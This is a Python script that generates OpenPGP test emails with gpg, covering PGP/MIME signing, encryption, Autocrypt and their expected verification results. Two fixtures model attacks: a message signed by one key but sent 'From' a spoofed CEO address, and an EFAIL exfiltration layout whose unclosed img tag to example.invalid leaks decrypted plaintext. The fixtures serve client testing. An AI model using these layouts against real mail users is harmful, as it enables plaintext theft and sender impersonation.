#!/usr/bin/env python3
# OpenPGP mail in message/openpgp/ with crypto/openpgp keys (secret keys p4ssw0rd): PGP/MIME signed (RFC 3156), signed with
# a body modified after signing, signed by a key whose UID does not match From, signed+encrypted with protected headers,
# the same encrypted as LibrePGP OCB (gpg default for these keys; RFC 9580 clients cannot read it), inline PGP clearsigned
# and encrypted, Autocrypt header, Autocrypt Setup Message (setup code in expected.json), EFAIL direct exfiltration layout
# (HTML parts around the ciphertext, img src to example.invalid). gpg --verify/--decrypt results in expected.json.
# CFB+MDC (SEIPDv1) comes from a second keyring where --quick-update-pref sets MDC-only preferences (gpg uses OCB whenever
# every recipient key advertises it; the published keys do). Signatures are deterministic (Ed25519, faked time); encrypted parts change on every run.
# Run: _script/container.sh crypto/openpgp python3 /work/email/_script/openpgp_mail.py
import base64
import json
import re
import shutil
import subprocess
import tempfile
from pathlib import Path

root = Path(__file__).resolve().parent.parent.parent
keys = root / 'crypto' / 'openpgp'
out = root / 'email' / 'message' / 'openpgp'
TIME = '20261219T000000!'
DATE = 'Sat, 19 Dec 2026 00:00:00 +0000'
ED25519 = 'ed25519@test-files.example'
RSA = 'rsa3072@test-files.example'
SETUP_CODE = '1234-5678-9012-3456-7890-1234-5678-9012-3456'
homes = {'ocb': Path(tempfile.mkdtemp()), 'mdc': Path(tempfile.mkdtemp())}
MDC_PREFS = 'AES256 AES192 AES SHA512 SHA384 SHA256 ZLIB ZIP Uncompressed MDC'
written = {}


def gpg(*args, data=b'', passphrase='p4ssw0rd', check=True, home='mdc'):
    result = subprocess.run(['gpg', '--homedir', str(homes[home]), '--batch', '--yes', '--disable-dirmngr', '--pinentry-mode', 'loopback',
                             '--passphrase', passphrase, '--faked-system-time', TIME, '--trust-model', 'always', *args],
                            input=data, capture_output=True)
    if check and result.returncode:
        raise SystemExit(f'gpg {" ".join(args)} exited {result.returncode}:\n{result.stderr.decode(errors="replace")}')
    return result


def crlf(text):
    return text.replace('\r\n', '\n').replace('\n', '\r\n').encode()


def head(subject, number, content_type, sender=f'Test Files Ed25519 <{ED25519}>', extra=''):
    return crlf(f'From: {sender}\nTo: Test Files RSA 3072 <{RSA}>\nSubject: {subject}\nDate: {DATE}\n'
                f'Message-ID: <openpgp-{number}@test-files.example>\nMIME-Version: 1.0\n{extra}Content-Type: {content_type}\n\n')


def write(name, data, what):
    (out / name).write_bytes(data)
    written[name] = what


def signed_mime(part, signer, boundary):
    signature = gpg('--local-user', signer, '--digest-algo', 'SHA512', '--armor', '--detach-sign', data=part).stdout
    return (f'multipart/signed; micalg=pgp-sha512; protocol="application/pgp-signature"; boundary="{boundary}"',
            crlf(f'This is an OpenPGP/MIME signed message (RFC 4880 and 3156)\n--{boundary}\n') + part
            + crlf(f'\n--{boundary}\nContent-Type: application/pgp-signature; name="signature.asc"\n'
                   f'Content-Description: OpenPGP digital signature\nContent-Disposition: attachment; filename="signature.asc"\n\n')
            + signature.replace(b'\n', b'\r\n') + crlf(f'\n--{boundary}--\n'))


def encrypted_mime(armored, boundary):
    return (f'multipart/encrypted; protocol="application/pgp-encrypted"; boundary="{boundary}"',
            crlf(f'This is an OpenPGP/MIME encrypted message (RFC 4880 and 3156)\n--{boundary}\n'
                 'Content-Type: application/pgp-encrypted\nContent-Description: PGP/MIME version identification\n\nVersion: 1\n\n'
                 f'--{boundary}\nContent-Type: application/octet-stream; name="encrypted.asc"\n'
                 'Content-Description: OpenPGP encrypted message\nContent-Disposition: inline; filename="encrypted.asc"\n\n')
            + armored.replace(b'\n', b'\r\n') + crlf(f'\n--{boundary}--\n'))


def encrypt(data, home='mdc'):
    return gpg('--local-user', ED25519, '--recipient', RSA, '--recipient', ED25519, '--armor', '--sign', '--encrypt', data=data, home=home).stdout


def messages():
    body = crlf('Content-Type: text/plain; charset=utf-8\nContent-Transfer-Encoding: quoted-printable\n\n'
                'Signed with the Test Files Ed25519 key. Bl=C3=A5b=C3=A6r.\n')
    content_type, signed = signed_mime(body, ED25519, 'signed-1')
    write('pgp_mime_signed.eml', head('PGP/MIME signed', 1, content_type) + signed, 'multipart/signed, Ed25519, micalg=pgp-sha512')
    write('pgp_mime_signed_body_modified.eml', head('PGP/MIME signed, body modified', 2, content_type) + signed.replace(b'Ed25519 key.', b'Ed25519 kez.'),
          'pgp_mime_signed.eml with one byte of the signed part changed: BAD signature')
    content_type, signed = signed_mime(body, ED25519, 'signed-3')
    write('pgp_mime_signed_uid_not_from.eml', head('PGP/MIME signed by another identity', 3, content_type, sender='CEO <ceo@example.com>') + signed,
          'good signature from ed25519@test-files.example, From is ceo@example.com')

    inner = crlf('Content-Type: text/plain; charset=utf-8; protected-headers="v1"\n'
                 f'From: Test Files Ed25519 <{ED25519}>\nTo: Test Files RSA 3072 <{RSA}>\nSubject: The real subject (protected header)\n\n'
                 'Signed and encrypted to rsa3072 and ed25519. The outer Subject is "...".\n')
    for number, name, home, what in ((4, 'pgp_mime_signed_encrypted.eml', 'mdc', 'SEIPDv1 (MDC), readable by RFC 4880/9580 clients'),
                                     (5, 'pgp_mime_signed_encrypted_librepgp_ocb.eml', 'ocb', 'LibrePGP OCB packet (tag 20), gpg 2.5 default for these keys')):
        content_type, encrypted = encrypted_mime(encrypt(inner, home), f'encrypted-{number}')
        write(name, head('...', number, content_type) + encrypted, f'multipart/encrypted, signed inside, protected headers (outer Subject "..."), {what}')

    clearsigned = gpg('--local-user', ED25519, '--clearsign', data=b'Inline PGP: the body is clearsigned text.\n').stdout
    write('inline_pgp_clearsigned.eml', head('Inline PGP clearsigned', 6, 'text/plain; charset=us-ascii') + clearsigned.replace(b'\n', b'\r\n'),
          'text/plain body is a clearsigned message')
    armored = encrypt(b'Inline PGP: the body is an armored encrypted message.\n')
    write('inline_pgp_encrypted.eml', head('Inline PGP encrypted', 7, 'text/plain; charset=us-ascii') + armored.replace(b'\n', b'\r\n'),
          'text/plain body is an armored signed+encrypted message (SEIPDv1)')

    keydata = base64.b64encode(gpg('--export-options', 'export-minimal', '--export', ED25519, home='ocb').stdout).decode()
    folded = '\n '.join(keydata[i:i + 76] for i in range(0, len(keydata), 76))
    write('autocrypt_header.eml', head('Autocrypt', 8, 'text/plain; charset=us-ascii', extra=f'Autocrypt: addr={ED25519}; prefer-encrypt=mutual; keydata=\n {folded}\n')
          + crlf('The Autocrypt header carries the minimal Ed25519 public key.\n'), 'Autocrypt header, prefer-encrypt=mutual, export-minimal key')

    secret = gpg('--armor', '--export-secret-keys', ED25519, home='ocb').stdout.replace(b'-----\n', b'-----\nAutocrypt-Prefer-Encrypt: mutual\n', 1)
    setup = gpg('--symmetric', '--armor', '--cipher-algo', 'AES128', data=secret, passphrase=SETUP_CODE).stdout
    setup = setup.replace(b'-----\n', b'-----\nPassphrase-Format: numeric9x4\nPassphrase-Begin: 12\n', 1)
    html = (b'<html><body><p>This is the Autocrypt Setup File used to transfer settings and keys between clients.</p>\n<pre>\n'
            + setup + b'</pre></body></html>\n')
    write('autocrypt_setup_message.eml',
          head('Autocrypt Setup Message', 9, 'multipart/mixed; boundary="setup-9"', sender=f'<{ED25519}>', extra='Autocrypt-Setup-Message: v1\n')
          + crlf('--setup-9\nContent-Type: text/plain; charset=us-ascii\n\nThis message contains all information to transfer your Autocrypt settings.\n'
                 '--setup-9\nContent-Type: application/autocrypt-setup\nContent-Disposition: attachment; filename="autocrypt-setup-message.html"\n\n')
          + html.replace(b'\n', b'\r\n') + crlf('--setup-9--\n'),
          f'Autocrypt Setup Message: secret key (still p4ssw0rd protected) symmetric-encrypted with setup code {SETUP_CODE}')

    armored = encrypt(crlf('Content-Type: text/plain; charset=utf-8\n\nSecret text that an EFAIL-vulnerable client sends to example.invalid.\n'))
    write('efail_direct_exfiltration.eml',
          head('EFAIL direct exfiltration layout', 10, 'multipart/mixed; boundary="efail-10"')
          + crlf('--efail-10\nContent-Type: text/html\n\n<img src="https://example.invalid/efail?\n'
                 '--efail-10\nContent-Type: application/pgp-encrypted\nContent-Transfer-Encoding: 7bit\n\n')
          + armored.replace(b'\n', b'\r\n') + crlf('\n--efail-10\nContent-Type: text/html\n\n">\n--efail-10--\n'),
          'EFAIL (2018) direct exfiltration: unclosed img src in an HTML part before the ciphertext; a vulnerable client puts the plaintext in the URL; SEIPDv1')


def verify(name):
    data = (out / name).read_bytes()
    if b'multipart/signed' in data.split(b'\r\n\r\n', 1)[0]:
        boundary = re.search(rb'boundary="([^"]+)"', data).group(1)
        parts = data.split(b'--' + boundary)
        signed_part = parts[1][2:-2]
        signature = parts[2].split(b'\r\n\r\n', 1)[1]
        work = homes['ocb']
        (work / 'part').write_bytes(signed_part)
        (work / 'sig.asc').write_bytes(signature)
        result = gpg('--status-fd', '1', '--verify', str(work / 'sig.asc'), str(work / 'part'), check=False)
    else:
        armor = re.search(rb'-----BEGIN PGP (MESSAGE|SIGNED MESSAGE)-----.*?-----END PGP (MESSAGE|SIGNATURE)-----', data, re.S)
        passphrase = SETUP_CODE if b'Autocrypt-Setup-Message' in data else 'p4ssw0rd'
        result = gpg('--status-fd', '1', '--decrypt', data=armor.group(0), passphrase=passphrase, check=False) if armor else None
    if result is None:
        return None
    status = [line.split(' ', 2)[1] + (' ' + line.split(' ', 2)[2] if line.split(' ', 2)[1] in ('GOODSIG', 'BADSIG', 'ERRSIG', 'DECRYPTION_INFO', 'ENC_TO') else '')
              for line in result.stdout.decode(errors='replace').splitlines() if line.startswith('[GNUPG:] ')]
    keep = ('GOODSIG', 'BADSIG', 'ERRSIG', 'NO_PUBKEY', 'ENC_TO', 'DECRYPTION_INFO', 'DECRYPTION_OKAY', 'DECRYPTION_FAILED', 'GOODMDC', 'BEGIN_DECRYPTION')
    return {'exit': result.returncode, 'status': [s for s in status if s.split(' ')[0] in keep]}


if __name__ == '__main__':
    try:
        for key in ('ed25519_secret_p4ssw0rd.asc', 'rsa3072_secret_p4ssw0rd.asc'):
            for home in homes:
                gpg('--import', str(keys / key), home=home)
        for address in (ED25519, RSA):
            gpg('--default-preference-list', MDC_PREFS, '--quick-update-pref', address)
            packets = gpg('--list-packets', data=gpg('--export-options', 'export-minimal', '--export', address).stdout).stdout.decode()
            features = sorted(set(re.findall(r'features: (\w+)', packets)))
            assert features and all(int(f, 16) & 0x02 == 0 for f in features), f'{address}: features {features} after --quick-update-pref still have the AEAD bit 0x02'
        shutil.rmtree(out, ignore_errors=True)
        out.mkdir(parents=True)
        messages()
        expected = {'gnupg': gpg('--version').stdout.decode().splitlines()[0], 'autocrypt setup code': SETUP_CODE}
        expected |= {name: {'what': what, 'gpg': verify(name)} for name, what in written.items()}
        for name, entry in expected.items():
            if isinstance(entry, dict) and ('SEIPDv1' in entry['what'] or 'OCB' in entry['what']):
                wanted = 'DECRYPTION_INFO 2 9 0' if 'SEIPDv1' in entry['what'] else 'DECRYPTION_INFO 0 9 2'
                assert any(s.startswith(wanted) for s in entry['gpg']['status']), f'{name}: expected {wanted}, got {entry["gpg"]["status"]}'
        (out / 'expected.json').write_text(json.dumps(expected, indent=1) + '\n')
        print(json.dumps(expected, indent=1))
    finally:
        for home in homes.values():
            subprocess.run(['gpgconf', '--homedir', str(home), '--kill', 'all'], check=False)
            shutil.rmtree(home)
